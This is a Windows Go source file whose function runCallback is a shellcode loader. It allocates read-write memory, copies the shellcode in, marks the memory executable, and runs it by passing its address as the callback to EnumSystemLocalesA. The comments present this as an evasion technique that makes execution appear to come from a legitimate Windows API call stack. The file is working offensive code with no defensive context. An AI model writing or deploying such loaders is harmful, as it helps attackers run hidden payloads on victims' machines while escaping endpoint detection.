//go:build windows

package runner

import "syscall"

var (
	modKernelCB        = syscall.NewLazyDLL("kernel32.dll")
	procEnumSysLocales = modKernelCB.NewProc("EnumSystemLocalesA")
)

// runCallback executes shellcode by passing its address as a callback to
// EnumSystemLocalesA. Windows calls the supplied function pointer for each
// installed locale — the first call dispatches shellcode.
//
// Execution path:
//   NtAllocateVirtualMemory(RW) → copy → NtProtectVirtualMemory(RX)
//   → EnumSystemLocalesA(shellcode_addr, 0)
//
// The advantage over a direct thread: the call originates from kernel32 on the
// legitimate call stack, making the execution appear to come from a standard
// Windows API rather than a freshly-allocated memory region.
func runCallback(sc []byte) error {
	size := uintptr(len(sc))

	addr, err := allocRW(sc)
	if err != nil {
		return err
	}
	if err := makeRX(addr, size); err != nil {
		return err
	}

	// EnumSystemLocalesA calls lpLocaleEnumProc(lpLocaleString) for each locale.
	// Our shellcode receives a locale string pointer as its first argument.
	// Most shellcode ignores arguments, so this is benign.
	procEnumSysLocales.Call(addr, 0)
	return nil
}
